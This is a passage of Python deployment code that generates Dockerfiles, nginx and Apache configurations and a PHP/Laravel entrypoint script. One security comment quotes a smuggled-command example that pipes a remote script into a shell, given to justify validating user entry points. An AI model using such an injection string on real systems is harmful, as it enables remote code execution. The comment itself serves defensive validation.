        r"(COPY\s+--from=builder\s+)/app/([^\s]+)",
        re.IGNORECASE,
    )

    def _sub(match: re.Match) -> str:
        prefix = match.group(1)
        old_path = match.group(2).rstrip("/")
        # Strip residual placeholder braces just in case
        old_path = old_path.replace("{", "").replace("}", "")
        first = old_path.split("/", 1)[0]
        if first in ("build", "dist", "out", "public", "www") or old_path == build_dir:
            return f"{prefix}/app/{build_dir}"
        return match.group(0)

    return pattern.sub(_sub, dockerfile)



def _is_nginx_compatible_cmd(cmd: str) -> bool:
    """True when CMD is safe to run inside nginx:alpine (no node runtime)."""
    c = (cmd or "").strip().lower()
    if not c:
        return False
    tokens = c.replace(",", " ").split()
    if tokens and tokens[0] in {"npx", "npm", "node", "yarn", "pnpm", "bun"}:
        return False
    if "serve" in tokens and "nginx" not in tokens:
        return False
    return bool(tokens) and (tokens[0] == "nginx" or c.startswith("/usr/sbin/nginx"))


def _resolve_spa_port(config, project_cfg, platform: str) -> int:
    """
    Port nginx listens on inside the container.

    Priority:
      1. Explicit DeploymentConfig.port (from Deploy.config["port"])
      2. Default 80 for nginx SPA (ignore CRA/Vite/Angular dev ports)
    """
    if config is not None and getattr(config, "port", None) is not None:
        try:
            p = int(config.port)
            if 1 <= p <= 65535:
                return p
        except (TypeError, ValueError):
            pass
    return 80


def _apply_spa_port(dockerfile: str, port: int) -> str:
    """Rewrite EXPOSE and, when port != 80, inject nginx default.conf."""
    import base64

    try:
        port = int(port)
    except (TypeError, ValueError):
        port = 80
    if not (1 <= port <= 65535):
        port = 80

    dockerfile = re.sub(
        r"^EXPOSE\s+\d+\s*$",
        f"EXPOSE {port}",
        dockerfile,
        flags=re.MULTILINE | re.IGNORECASE,
    )
    if not re.search(r"^EXPOSE\s+", dockerfile, re.MULTILINE | re.IGNORECASE):
        dockerfile = re.sub(
            r"(^CMD\s+)",
            f"EXPOSE {port}\n\n\\1",
            dockerfile,
            count=1,
            flags=re.MULTILINE,
        )

    # Always install an explicit SPA server configuration. Relying on the
    # upstream nginx default config is fragile behind a reverse proxy and can
    # route asset requests differently from browser navigation requests.
    conf = (
        "server {\n"
        f"    listen {port};\n"
        "    server_name _;\n"
        "    root /usr/share/nginx/html;\n"
        "    index index.html;\n"
        "    include /etc/nginx/mime.types;\n"
        "    location ~* \\.(?:css|js|mjs|map|json|png|jpg|jpeg|gif|svg|ico|webp|avif|woff|woff2|ttf|otf|eot)$ {\n"
        "        try_files $uri =404;\n"
        "        access_log off;\n"
        "        expires 7d;\n"
        "        add_header Cache-Control \"public, max-age=604800, immutable\" always;\n"
        "    }\n"
        "    location / {\n"
        "        try_files $uri $uri/ /index.html;\n"
        "    }\n"
        "}\n"
    )
    b64 = base64.b64encode(conf.encode("utf-8")).decode("ascii")
    inject = (
        f"\n# SPA listen port override ({port})\n"
        f"RUN echo '{b64}' | base64 -d > /etc/nginx/conf.d/default.conf\n"
    )
    # Insert just before the last EXPOSE (final stage)
    matches = list(re.finditer(r"^EXPOSE\s+\d+\s*$", dockerfile, re.MULTILINE | re.IGNORECASE))
    if matches:
        m = matches[-1]
        dockerfile = dockerfile[: m.start()] + inject + dockerfile[m.start() :]
    else:
        dockerfile = dockerfile.rstrip() + "\n" + inject
    return dockerfile


def _render_node_family(platform, dockerfile_template, tar_stream, config, logger):
    """
    Render Node / Next.js / React / Vue / Angular / Vite Dockerfiles.

    Rules
    -----
    * Multi-stage nginx SPA templates (react, vue, angular, static-like):
      - Fix the builder→nginx COPY path so it matches the real build output
        (CRA ``build``, Vite/Vue ``dist``, Angular ``dist/<project>``, …).
      - Keep the nginx CMD; do NOT replace it with ``npx serve``.
    * Runtime Node apps (nextjs, express, plain nodejs):
      - Honour user entry_point, then ProjectConfig.start_command, then template.
    * Package-manager install line is always swapped when detector provides one.
    """
    entry_point_override = None
    if config is not None:
        # SECURITY: validate user-supplied entry_point override before it
        # flows into supervisord command= or Dockerfile CMD.  Without this,
        # a value like "gunicorn app:app; curl evil.sh | sh" would execute
        # arbitrary shell commands inside the container at runtime.
        _raw_ep = (config.entry_point or "").strip() or None
        if _raw_ep:
            try:
                entry_point_override = validate_shell_command(_raw_ep)
            except DeploymentValidationError:
                # Re-raise with a clearer message
                raise
        else:
            entry_point_override = None

    project_cfg = None
    try:
        from .platform_bridge import get_project_cfg
        project_cfg = get_project_cfg(config) if config else None
    except Exception:
        project_cfg = None

    info = resolve_node_entrypoint(tar_stream) or {}

    # User may pass build_dir via Deploy.config → environment or a top-level field
    user_bd = None
    if config is not None:
        user_bd = getattr(config, "build_dir", None)
        if not user_bd and isinstance(getattr(config, "environment", None), dict):
            user_bd = config.environment.get("BUILD_DIR") or config.environment.get("build_dir")
    build_dir = _resolve_spa_build_dir(
        platform,
        project_cfg,
        info,
        tar_stream=tar_stream,
        user_build_dir=user_bd,
    )

    if logger:
        logger.info(
            "entrypoint_detection",
            f"Node package detected (framework={info.get('framework')}).",
            progress=12,
            details={
                **info,
                "from_platforms": bool(project_cfg),
                "package_manager": getattr(project_cfg, "package_manager", None) if project_cfg else None,
                "start_command": getattr(project_cfg, "start_command", None) if project_cfg else None,
                "build_dir": build_dir,
                "detected_build_dir": getattr(project_cfg, "build_dir", None) if project_cfg else None,
            },
        )

    rendered = dockerfile_template.replace("{MIRROR_DOCKER}", MIRROR_DOCKER)

    package_manager = (getattr(config, "package_manager", None) if config else None) or (getattr(project_cfg, "package_manager", None) if project_cfg else None) or _detect_node_package_manager_from_tar(tar_stream)
    rendered = _prepare_node_package_manager(rendered, package_manager)
    install_cmd = (getattr(config, "install_command", None) if config else None) or (getattr(project_cfg, "install_command", None) if project_cfg else None)
    build_cmd = (getattr(config, "build_command", None) if config else None) or (getattr(project_cfg, "build_command", None) if project_cfg else None)

    # Global Node/React templates use deployment-time tokens. Commands are
    # resolved only after project detection, so React/Vite/CRA do not depend
    # on a hard-coded global `npm run build`.
    if "__DEPLOY_INSTALL_COMMAND__" in rendered:
        rendered = rendered.replace(
            "__DEPLOY_INSTALL_COMMAND__",
            f"RUN {str(install_cmd or _default_node_install_command(package_manager)).strip()}",
        )
    elif install_cmd:
        rendered = _swap_npm_install(rendered, str(install_cmd))

    if "__DEPLOY_BUILD_COMMAND__" in rendered:
        rendered = rendered.replace(
            "__DEPLOY_BUILD_COMMAND__",
            f"RUN {str(build_cmd or f'{package_manager} run build').strip()}",
        )
    elif build_cmd and re.search(r"^RUN\s+[^\n]*(?:npm|pnpm|yarn|bun)\s+(?:run\s+)?build[^\n]*$", rendered, re.M):
        rendered = re.sub(r"^RUN\s+[^\n]*(?:npm|pnpm|yarn|bun)\s+(?:run\s+)?build[^\n]*$", f"RUN {str(build_cmd).strip()}", rendered, count=1, flags=re.M)

    # Point npm/pnpm/yarn at the operator-configured mirror (MIRROR_NPM /
    # SystemSetting mirror.npm) before the first install step.
    rendered = _inject_npm_registry_into_dockerfile(
        rendered, package_manager=package_manager or "npm", config=config
    )

    # Always correct SPA copy paths when the template is nginx multi-stage
    if _is_nginx_spa_template(rendered):
        before = rendered
        rendered = _fix_spa_copy_paths(rendered, build_dir)

        # Resolve listen port for nginx (default 80). User may override via
        # DeploymentConfig.port / Deploy.config["port"].
        spa_port = _resolve_spa_port(config, project_cfg, platform)

        rendered = _apply_spa_port(rendered, spa_port)

        if logger:
            logger.info(
                "dockerfile_generation",
                f"SPA nginx image: build_dir=/app/{build_dir}, port={spa_port}",
                progress=14,
                details={
                    "build_dir": build_dir,
                    "port": spa_port,
                    "platform": platform,
                    "path_rewritten": rendered != before,
                    "framework": getattr(project_cfg, "framework", None) if project_cfg else (info or {}).get("framework"),
                },
            )

        # NEVER inject "npx serve" / node CMDs into an nginx-only final stage.
        # Only honour a user entry_point when it is clearly an nginx-compatible
        # command (starts with nginx) – otherwise keep the template CMD.
        if entry_point_override and _is_nginx_compatible_cmd(entry_point_override):
            if logger:
                logger.info(
                    "dockerfile_generation",
                    f"Using nginx-compatible entry_point: {entry_point_override}",
                    progress=15,
                )
            return _replace_cmd(rendered, entry_point_override)

        if entry_point_override and logger:
            logger.info(
                "dockerfile_generation",
                f"Ignoring non-nginx entry_point on SPA template: {entry_point_override!r}",
                progress=15,
                details={"reason": "final stage is nginx:alpine (no node/npx)"},
            )

        if logger:
            logger.info(
                "dockerfile_generation",
                "Nginx SPA template – CMD=nginx, static files from build_dir.",
                progress=15,
                details={"build_dir": build_dir, "port": spa_port},
            )
        return rendered

    # ---- runtime Node apps (Next.js, Express, plain Node) ----
    if entry_point_override:
        return _replace_cmd(rendered, entry_point_override)

    if project_cfg and project_cfg.start_command:
        detected_start = project_cfg.start_command
        # The final runtime Node image always contains npm. When dependencies
        # were installed with pnpm/yarn/bun, invoking that package manager in
        # the final stage can fail because it is only needed in the builder.
        # npm run <script> uses the same node_modules and avoids that runtime
        # dependency.
        if isinstance(detected_start, str):
            m = re.match(r"^(?:pnpm|yarn|bun)(?:\s+run)?\s+(.+)$", detected_start.strip())
            if m and not detected_start.strip().startswith(("npm ", "node ")):
                detected_start = f"npm run {m.group(1).strip()}"
        if logger:
            logger.info(
                "dockerfile_generation",
                f"Using detected start command: {project_cfg.start_command}",
                progress=15,
                details={
                    "start_command": detected_start,
                    "build_dir": build_dir,
                    "framework": getattr(project_cfg, "framework", None),
                },
            )
        return _replace_cmd(rendered, detected_start)

    if logger:
        logger.info(
            "dockerfile_generation",
            "Using template default start command (platforms/ detection incomplete)",
            progress=15,
        )
    return rendered


def _php_member_names(tar_stream) -> list[str]:
    """Return normalized file paths from the deployment archive."""
    if tar_stream is None:
        return []
    names: list[str] = []
    try:
        import tarfile as _tf

        tar_stream.seek(0)
        with _tf.open(fileobj=tar_stream, mode="r:*") as tar:
            for member in tar.getmembers():
                if not member.isfile() and not member.isdir():
                    continue
                n = member.name.replace("\\", "/").lstrip("./")
                if not n or n in {".", ".."} or "/../" in f"/{n}/":
                    continue
                names.append(n)
        tar_stream.seek(0)
    except Exception:
        try:
            tar_stream.seek(0)
        except Exception:
            pass
    return names


def _detect_php_document_root(
    tar_stream,
    *,
    user_override: str | None = None,
    project_cfg=None,
) -> str:
    """
    Resolve Apache DocumentRoot relative to ``/var/www/html`` **after**
    the build-context flatten step.

    The image build strips a single top-level archive directory (GitHub
    zips, commit-hash folders, etc.).  Therefore this function always
    returns a path relative to the *application* root, never including
    that outer wrapper directory.

    Returns a relative path such as ``""`` (→ ``/var/www/html``) or
    ``"public"``.  Never returns an absolute path.

    Priority
    --------
    1. Explicit user override (Deploy.config document_root / DOCUMENT_ROOT)
    2. Laravel / Symfony style: shallowest ``…/public/index.php``
    3. Plain PHP: shallowest ``index.php``
    4. Platform inspect hint (``static_dir`` / ``document_root``)
    5. Fallback: ``""`` → ``/var/www/html``
    """
    def _clean_rel(path: str) -> str:
        p = (path or "").replace("\\", "/").strip().lstrip("./").rstrip("/")
        if p in {"", ".", ".."} or p.startswith("/") or "/../" in f"/{p}/":
            return ""
        return p

    def _strip_prefix(rel: str, prefix: str) -> str:
        """Remove a single top-level archive directory from *rel*."""
        if not prefix or not rel:
            return rel
        if rel == prefix:
            return ""
        if rel.startswith(prefix + "/"):
            return rel[len(prefix) + 1 :]
        return rel

    if user_override and str(user_override).strip():
        # User overrides are relative to the app root (post-flatten).
        return _clean_rel(str(user_override))

    names = _php_member_names(tar_stream)
    if not names:
        if project_cfg is not None:
            sd = getattr(project_cfg, "static_dir", None) or getattr(
                project_cfg, "document_root", None
            )
            if sd and str(sd).strip().lower() in ("public", "web", "www"):
                return _clean_rel(str(sd))
        return ""

    file_names = [n for n in names if not n.endswith("/")]
    # The image build strips a single top-level archive directory via
    # flatten_single_toplevel; use the shared helper so every path this
    # function returns is relative to the *post-flatten* build context.
    single_prefix = detect_archive_wrapper(names)

    def _depth(path: str) -> int:
        return path.count("/")

    public_indexes = [
        n for n in file_names
        if n.endswith("/public/index.php") or n == "public/index.php"
    ]
    plain_indexes = [
        n for n in file_names
        if n == "index.php" or n.endswith("/index.php")
    ]

    chosen_index: str | None = None
    if public_indexes:
        chosen_index = min(public_indexes, key=_depth)
    elif plain_indexes:
        chosen_index = min(plain_indexes, key=_depth)

    if chosen_index:
        rel = chosen_index.rsplit("/", 1)[0] if "/" in chosen_index else ""
        # Critical: image build flattens single_prefix, so DocumentRoot
        # must be relative to the *inner* app root.
        return _clean_rel(_strip_prefix(rel, single_prefix))

    if project_cfg is not None:
        sd = getattr(project_cfg, "static_dir", None) or getattr(
            project_cfg, "document_root", None
        )
        if sd and str(sd).strip():
            # project_cfg paths are already relative to the app root
            return _clean_rel(str(sd))

    # No index.php found — still do not return the wrapper dir; after
    # flatten the app root *is* /var/www/html.
    return ""


def _apply_php_document_root(dockerfile: str, document_root_rel: str) -> str:
    """
    Point Apache DocumentRoot at the real application path inside the image.

    ``document_root_rel`` is relative to ``/var/www/html`` (may be empty).

    Writes a literal 000-default.conf (via base64) so Apache always serves
    the correct directory even when the zip unpacks into a single top-level
    folder. Strips older ``sed ... APACHE_DOCUMENT_ROOT`` lines that would
    nest the path (e.g. /var/www/html/App/App).
    """
    rel = (document_root_rel or "").replace("\\", "/").strip().lstrip("./").rstrip("/")
    if rel in {".", ".."} or rel.startswith("/") or "/../" in f"/{rel}/":
        rel = ""
    absolute = f"/var/www/html/{rel}" if rel else "/var/www/html"

    # 1) ENV
    if re.search(r"^ENV\s+APACHE_DOCUMENT_ROOT=", dockerfile, re.MULTILINE):
        dockerfile = re.sub(
            r"^ENV\s+APACHE_DOCUMENT_ROOT=.*$",
            f"ENV APACHE_DOCUMENT_ROOT={absolute}",
            dockerfile,
            count=1,
            flags=re.MULTILINE,
        )
    else:
        dockerfile = re.sub(
            r"(^FROM\s+[^\n]+\n)",
            rf"\1\nENV APACHE_DOCUMENT_ROOT={absolute}\n",
            dockerfile,
            count=1,
            flags=re.MULTILINE,
        )

    # 2) Remove previous auto block
    dockerfile = re.sub(
        r"\n# --- Apache DocumentRoot \(auto\) ---[\s\S]*?(?=\n(?:RUN|COPY|WORKDIR|EXPOSE|CMD|ENTRYPOINT|ENV|FROM|#)|$)",
        "\n",
        dockerfile,
        count=1,
    )

    # 3) Strip generic sed that rewrites /var/www/html -> ${ENV}
    dockerfile = re.sub(
        r"\s*&&\s*sed\s+-ri\s+-e\s+'s!/var/www/html!\$\{APACHE_DOCUMENT_ROOT\}!g'\s+/etc/apache2/sites-available/\*\.conf",
        "",
        dockerfile,
    )
    dockerfile = re.sub(
        r"\s*&&\s*sed\s+-ri\s+-e\s+'s!/var/www/!\$\{APACHE_DOCUMENT_ROOT\}!g'\s+/etc/apache2/apache2\.conf\s+/etc/apache2/conf-available/\*\.conf",
        "",
        dockerfile,
    )

    # Real newlines in the conf body (base64-encoded into the Dockerfile so
    # we never depend on printf \n expansion or shell quoting).
    conf_body = (
        "ServerName localhost\n"
        "<VirtualHost *:80>\n"
        "    ServerAdmin webmaster@localhost\n"
        "    SetEnv HTTPS on\n"
        "    SetEnv REQUEST_SCHEME https\n"
        f"    DocumentRoot {absolute}\n"
        f"    <Directory {absolute}>\n"
        "        Options FollowSymLinks\n"
        "        AllowOverride All\n"
        "        Require all granted\n"
        "        DirectoryIndex index.php index.html\n"
        "        <IfModule mod_rewrite.c>\n"
        "            RewriteEngine On\n"
        "            RewriteCond %{REQUEST_FILENAME} -f [OR]\n"
        "            RewriteCond %{REQUEST_FILENAME} -d\n"
        "            RewriteRule ^ - [END]\n"
        "        </IfModule>\n"
        "    </Directory>\n"
        "    <FilesMatch \"\\.(css|js|mjs|map|json|svg|svgz|webp|avif|png|jpe?g|gif|ico|woff2?|ttf|otf|eot)$\">\n"
        "        Require all granted\n"
        "    </FilesMatch>\n"
        "    ErrorLog ${APACHE_LOG_DIR}/error.log\n"
        "    CustomLog ${APACHE_LOG_DIR}/access.log combined\n"
        "</VirtualHost>\n"
    )
    b64 = base64.b64encode(conf_body.encode("utf-8")).decode("ascii")

    # Write the full VirtualHost via base64 — do NOT run a follow-up sed
    # that rewrites "DocumentRoot /var/www/html" because the conf we just
    # wrote already contains the correct absolute path; a prefix sed would
    # double it (e.g. /var/www/html/HASH → /var/www/html/HASH/HASH).
    apache_block = (
        "\n# --- Apache DocumentRoot (auto) ---\n"
        f"RUN echo '{b64}' | base64 -d > /etc/apache2/sites-available/000-default.conf "
        "&& sed -i 's/AllowOverride None/AllowOverride All/g' /etc/apache2/apache2.conf "
        "&& (grep -q '^ServerName ' /etc/apache2/apache2.conf || echo 'ServerName localhost' >> /etc/apache2/apache2.conf) "
        "&& a2enmod rewrite headers mime dir expires alias "
        "&& apache2ctl configtest "
        f"&& (test -d {absolute} || (echo \"WARNING: DocumentRoot {absolute} missing\" >&2))\n"
    )

    if re.search(r"^COPY\s+\.\s+/var/www/html/?\s*$", dockerfile, re.MULTILINE):
        dockerfile = re.sub(
            r"^(COPY\s+\.\s+/var/www/html/?\s*)$",
            lambda m: m.group(1) + "\n" + apache_block,
            dockerfile,
            count=1,
            flags=re.MULTILINE,
        )
    else:
        dockerfile = dockerfile.rstrip() + "\n" + apache_block

    dockerfile = re.sub(r"\n{3,}", "\n\n", dockerfile)
    # Drop orphan backslash runs left by sed-line removal
    while " \\ \\ " in dockerfile or "\\ \\ \\" in dockerfile:
        dockerfile = dockerfile.replace(" \\ \\ ", " ")
        dockerfile = dockerfile.replace("\\ \\ \\", "\\")
    return dockerfile



def _php_app_root(doc_root_rel: str) -> str:
    """
    Container path of the PHP application root (where composer.json /
    artisan live), derived from the DocumentRoot.

    ``"public"`` or ``"backend/public"`` → ``/var/www/html`` resp.
    ``/var/www/html/backend``; any other document root is used as-is.
    """
    rel = (doc_root_rel or "").replace("\\", "/").strip().strip("/")
    if not rel:
        return "/var/www/html"
    if rel == "public" or rel.endswith("/public"):
        parent = rel[: -len("/public")].rstrip("/") if rel.endswith("/public") else ""
        return f"/var/www/html/{parent}" if parent else "/var/www/html"
    return f"/var/www/html/{rel}"


# Old laravel template hoist: when composer.json was not at /var/www/html it
# deleted EVERYTHING else in the build context (including sibling frontend
# projects) and moved the composer directory up.  App-root-aware rendering
# replaced it; strip it defensively from stale templates.
_DESTRUCTIVE_HOIST_RE = re.compile(
    r"RUN if \[ ! -f composer\.json \]; then \\\n"
    r"(?:[^\n]*\\\n)*?[^\n]*rm -rf \"\$tmp\"; \\\n"
    r"\s*fi; \\\n"
    r"\s*fi\n"
)


def _strip_destructive_hoist(dockerfile: str) -> str:
    if "rm -rf" not in dockerfile or "composer.json" not in dockerfile:
        return dockerfile
    return _DESTRUCTIVE_HOIST_RE.sub("", dockerfile, count=1)


_PHP_EXT_PACKAGE_MAP = {
    "intl": ("libicu-dev", "intl"),
    "zip": ("libzip-dev", "zip"),
    "gd": ("libfreetype6-dev libjpeg62-turbo-dev libpng-dev", "gd"),
    "pgsql": ("libpq-dev", "pdo_pgsql"),
    "pdo_pgsql": ("libpq-dev", "pdo_pgsql"),
    "soap": ("libxml2-dev", "soap"),
    "bcmath": ("", "bcmath"),
    "mbstring": ("", "mbstring"),
    "opcache": ("", "opcache"),
    "mysqli": ("", "mysqli"),
    "pdo_mysql": ("", "pdo_mysql"),
}


def _composer_info(tar_stream) -> dict:
    info = {"php_constraint": None, "extensions": []}
    try:
        import json as _json
        import tarfile as _tf
        tar_stream.seek(0)
        with _tf.open(fileobj=tar_stream, mode="r:*") as tar:
            candidates = [m for m in tar.getmembers() if m.isfile() and m.name.replace("\\", "/").lstrip("./").endswith("composer.json")]
            candidate = min(candidates, key=lambda m: m.name.count("/"), default=None)
            if candidate is not None:
                f = tar.extractfile(candidate)
                if f is not None:
                    data = _json.loads(f.read().decode("utf-8", "ignore"))
                    req = dict(data.get("require") or {})
                    info["php_constraint"] = str(req.get("php")) if req.get("php") else None
                    info["extensions"] = sorted({str(k)[4:].lower() for k in req if str(k).lower().startswith("ext-")})
    except Exception:
        pass
    finally:
        try:
            tar_stream.seek(0)
        except Exception:
            pass
    return info


def _php_min_version(constraint: str | None) -> str | None:
    """
    Extract the highest PHP 8.x minor mentioned in a composer constraint
    (e.g. ``^8.4``, ``>=8.4.1``, ``8.3.*`` → ``8.4`` / ``8.3``).
    """
    if not constraint:
        return None
    versions = re.findall(r"\b(8\.\d+)\b", str(constraint))
    if not versions:
        return None
    return max(versions, key=lambda v: tuple(map(int, v.split("."))))


def _resolve_php_image_version(
    *,
    constraint: str | None,
    is_laravel: bool,
    configured: str | None = None,
) -> str:
    """
    Pick the Docker PHP tag (e.g. ``8.4``) for the image.

    Priority: composer.json constraint > explicit config > Laravel default 8.4
    > plain PHP default 8.2.
    """
    from_constraint = _php_min_version(constraint)
    if from_constraint:
        return from_constraint
    if configured and re.match(r"^8\.\d+", str(configured).strip()):
        return str(configured).strip().split("-")[0]
    if is_laravel:
        return "8.4"
    return "8.2"


def _inject_php_extensions(dockerfile: str, extensions: list[str]) -> str:
    apt_packages = set()
    php_extensions = set()
    for ext in extensions:
        meta = _PHP_EXT_PACKAGE_MAP.get(ext)
        if not meta:
            continue
        pkg, php_ext = meta
        if pkg:
            apt_packages.update(pkg.split())
        php_extensions.add(php_ext)
    if not php_extensions and not apt_packages:
        return dockerfile
    blocks = ["\n# --- Composer-required PHP extensions ---"]
    if apt_packages:
        blocks.append(
            "RUN apt-get update && apt-get install -y --no-install-recommends "
            + " ".join(sorted(apt_packages))
            + " && rm -rf /var/lib/apt/lists/*"
        )
    existing = dockerfile.lower()
    install = [e for e in sorted(php_extensions) if not re.search(r"docker-php-ext-install[^\n]*\b"+re.escape(e)+r"\b", existing, re.I)]
    if install:
        blocks.append("RUN docker-php-ext-install " + " ".join(install))
    return dockerfile.rstrip() + "\n" + "\n".join(blocks) + "\n"


def _detect_php_project(tar_stream) -> dict:
    """
    Inspect the deployment archive for PHP framework / schema signals.

    Returns keys:
      is_laravel, has_composer, has_artisan, schema_files, has_vendor.
    """
    info = {
        "is_laravel": False,
        "has_composer": False,
        "has_artisan": False,
        "schema_files": [],
        "has_vendor": False,
        "composer": {"php_constraint": None, "extensions": []},
    }
    if tar_stream is None:
        return info
    try:
        import tarfile as _tf
        import json as _json

        tar_stream.seek(0)
        with _tf.open(fileobj=tar_stream, mode="r:*") as tar:
            names = []
            for member in tar.getmembers():
                n = member.name.replace("\\", "/").lstrip("./")
                if not n or n in {".", ".."} or "/../" in f"/{n}/":
                    continue
                names.append(n)

            for n in names:
                base = n.rsplit("/", 1)[-1]
                depth = 0 if "/" not in n else n.count("/")
                # Accept composer.json up to depth 3 (wrapper/app/composer.json)
                if base == "composer.json" and depth <= 3:
                    info["has_composer"] = True
                    try:
                        m = next(
                            (
                                x
                                for x in tar.getmembers()
                                if x.name.replace("\\", "/").lstrip("./") == n
                            ),
                            None,
                        )
                        if m is not None:
                            fobj = tar.extractfile(m)
                            if fobj is not None:
                                pkg = _json.loads(
                                    fobj.read().decode("utf-8", "ignore")
                                )
                                req = {
                                    **(pkg.get("require") or {}),
                                    **(pkg.get("require-dev") or {}),
                                }
                                if any(k.startswith("laravel/") for k in req):
                                    info["is_laravel"] = True
                                # Collect ext-* for later injection
                                info["composer"]["php_constraint"] = (
                                    str(req["php"]) if req.get("php") else None
                                )
                                info["composer"]["extensions"] = sorted(
                                    {
                                        str(k)[4:].lower()
                                        for k in req
                                        if str(k).lower().startswith("ext-")
                                    }
                                )
                    except Exception:
                        pass
                if base == "artisan" and depth <= 3:
                    info["has_artisan"] = True
                    info["is_laravel"] = True
                # Only treat as "vendor present" when autoload.php exists
                if n.endswith("vendor/autoload.php") and not n.endswith(
                    "vendor/autoload.php/"
                ):
                    info["has_vendor"] = True

            schema_candidates = (
                "schema.sql",
                "database.sql",
                "db.sql",
                "init.sql",
                "migrate.sql",
                "migrations.sql",
                "sql/schema.sql",
                "sql/init.sql",
                "database/schema.sql",
                "database/init.sql",
                "install/schema.sql",
                "install.sql",
            )
            name_set = set(names)
            for cand in schema_candidates:
                if cand in name_set:
                    info["schema_files"].append(cand)
                    continue
                for n in names:
                    if n.endswith("/" + cand) and n.count("/") <= 2:
                        info["schema_files"].append(n)
                        break

            sql_files = sorted(
                n
                for n in names
                if n.endswith(".sql")
                and n.count("/") <= 2
                and not n.startswith("vendor/")
                and "test" not in n.lower()
            )
            for n in sql_files:
                if n not in info["schema_files"] and len(info["schema_files"]) < 5:
                    info["schema_files"].append(n)

        tar_stream.seek(0)
        info["composer"] = _composer_info(tar_stream)
        tar_stream.seek(0)
    except Exception:
        try:
            tar_stream.seek(0)
        except Exception:
            pass
    return info


def _php_entrypoint_script(
    *,
    is_laravel: bool,
    schema_files: list,
    doc_root_rel: str = "",
) -> str:
    """
    Shell entrypoint that:
      1. Ensures vendor/ via composer if missing (Laravel #1 failure mode)
      2. Waits for DB
      3. Runs migrations / schema
      4. Starts Apache
    """
    app_root = "/var/www/html"
    if doc_root_rel:
        if doc_root_rel.endswith("/public"):
            parent = doc_root_rel[: -len("/public")].rstrip("/")
            app_root = f"/var/www/html/{parent}" if parent else "/var/www/html"
        elif doc_root_rel == "public":
            app_root = "/var/www/html"
        else:
            app_root = f"/var/www/html/{doc_root_rel}".rstrip("/") or "/var/www/html"

    safe_schemas = [
        s for s in (schema_files or [])
        if s and ".." not in s and not s.startswith("/") and not s.startswith("\\")
    ]
    schema_list = " ".join(f'"{s}"' for s in safe_schemas)

    lines = [
        "#!/bin/bash",
        "set -e",
        f'APP_ROOT="{app_root}"',
        'cd "$APP_ROOT" 2>/dev/null || cd /var/www/html || true',
        "",
        'DB_HOST="${DB_HOST:-${MYSQL_HOST:-}}"',
        'DB_PORT="${DB_PORT:-${MYSQL_PORT:-3306}}"',
        'DB_USER="${DB_USERNAME:-${DB_USER:-${MYSQL_USER:-root}}}"',
        'DB_PASS="${DB_PASSWORD:-${MYSQL_PASSWORD:-${MYSQL_ROOT_PASSWORD:-}}}"',
        'DB_NAME="${DB_DATABASE:-${MYSQL_DATABASE:-}}"',
        "",
        # ------------------------------------------------------------------
        # Ensure Composer dependencies exist.  Build-time install can be
        # skipped (stale template, missing composer.json detection, network
        # failure).  Without vendor/autoload.php Laravel fatals immediately.
        # ------------------------------------------------------------------
        "ensure_composer_vendor() {",
        '  if [ -f "$APP_ROOT/vendor/autoload.php" ]; then',
        '    echo "[entrypoint] vendor/autoload.php present."',
        "    return 0",
        "  fi",
        '  if [ ! -f "$APP_ROOT/composer.json" ]; then',
        '    echo "[entrypoint] WARNING: no composer.json and no vendor/ — app may fail."',
        "    return 0",
        "  fi",
        '  echo "[entrypoint] vendor/ missing — running composer install ..."',
        "  export COMPOSER_ALLOW_SUPERUSER=1 COMPOSER_MEMORY_LIMIT=-1",
        "  if ! command -v composer >/dev/null 2>&1; then",
        '    echo "[entrypoint] composer binary missing; downloading ..."',
        "    php -r \"copy('https://getcomposer.org/installer', 'composer-setup.php');\" \\",
        "      && php composer-setup.php --install-dir=/usr/local/bin --filename=composer \\",
        "      && rm -f composer-setup.php \\",
        "      || { echo '[entrypoint] ERROR: cannot install composer' >&2; return 1; }",
        "  fi",
        '  cd "$APP_ROOT"',
        "  composer install \\",
        "    --no-dev \\",
        "    --prefer-dist \\",
        "    --no-interaction \\",
        "    --no-progress \\",
        "    --optimize-autoloader \\",
        "    --no-scripts \\",
        "    || { echo '[entrypoint] ERROR: composer install failed' >&2; return 1; }",
        '  if [ ! -f "$APP_ROOT/vendor/autoload.php" ]; then',
        '    echo "[entrypoint] ERROR: vendor/autoload.php still missing after composer install" >&2',
        "    return 1",
        "  fi",
        '  echo "[entrypoint] composer install finished."',
        "  return 0",
        "}",
        "",
        # Always run for Laravel: package:discover, storage, SQLite, APP_KEY.
        "bootstrap_laravel() {",
        '  if [ ! -f "$APP_ROOT/artisan" ]; then return 0; fi',
        '  cd "$APP_ROOT" || return 0',
        '  mkdir -p storage/framework/cache storage/framework/sessions '
        "storage/framework/views storage/logs bootstrap/cache",
        "  chmod -R ug+rwx storage bootstrap/cache 2>/dev/null || true",
        '  DB_CONN="${DB_CONNECTION:-}"',
        '  if [ -z "$DB_CONN" ] && [ -f .env ]; then',
        "    DB_CONN=$(grep -E '^DB_CONNECTION=' .env 2>/dev/null | head -n1 | cut -d= -f2- | tr -d '\\r' | tr -d '\"' | tr -d \"'\")",
        "  fi",
        '  if [ -z "$DB_CONN" ] && [ -f .env.example ]; then',
        "    DB_CONN=$(grep -E '^DB_CONNECTION=' .env.example 2>/dev/null | head -n1 | cut -d= -f2- | tr -d '\\r' | tr -d '\"' | tr -d \"'\")",
        "  fi",
        '  if [ -z "$DB_CONN" ]; then',
        '    if [ -n "$DB_HOST" ]; then DB_CONN="mysql"; else DB_CONN="sqlite"; fi',
        '  fi',
        '  DB_CONN=$(echo "$DB_CONN" | tr "[:upper:]" "[:lower:]")',
        '  export DB_CONNECTION="$DB_CONN"',
        '  if [ "$DB_CONN" = "sqlite" ]; then',
        '    echo "[entrypoint] SQLite detected — ensuring database file"',
        "    mkdir -p database",
        '    DB_FILE="${DB_DATABASE:-}"',
        '    if [ -z "$DB_FILE" ] || [ "$DB_FILE" = "database" ]; then',
        '      DB_FILE="$APP_ROOT/database/database.sqlite"',
        "    fi",
        '    case "$DB_FILE" in',
        "      /*) ;;",
        '      *) DB_FILE="$APP_ROOT/$DB_FILE" ;;',
        "    esac",
        '    if [ ! -f "$DB_FILE" ]; then',
        '      if touch "$DB_FILE" 2>/dev/null; then',
        '        echo "[entrypoint] SQLite database file created at $DB_FILE"',
        '      else',
        '        echo "[entrypoint] WARNING: SQLite database path is not writable: $DB_FILE" >&2',
        '        echo "[entrypoint] Mount a writable volume for SQLite or use an external database." >&2',
        '      fi',
        "    fi",
        '    chmod ug+rw "$DB_FILE" 2>/dev/null || true',
        '    export DB_DATABASE="$DB_FILE"',
        "  fi",
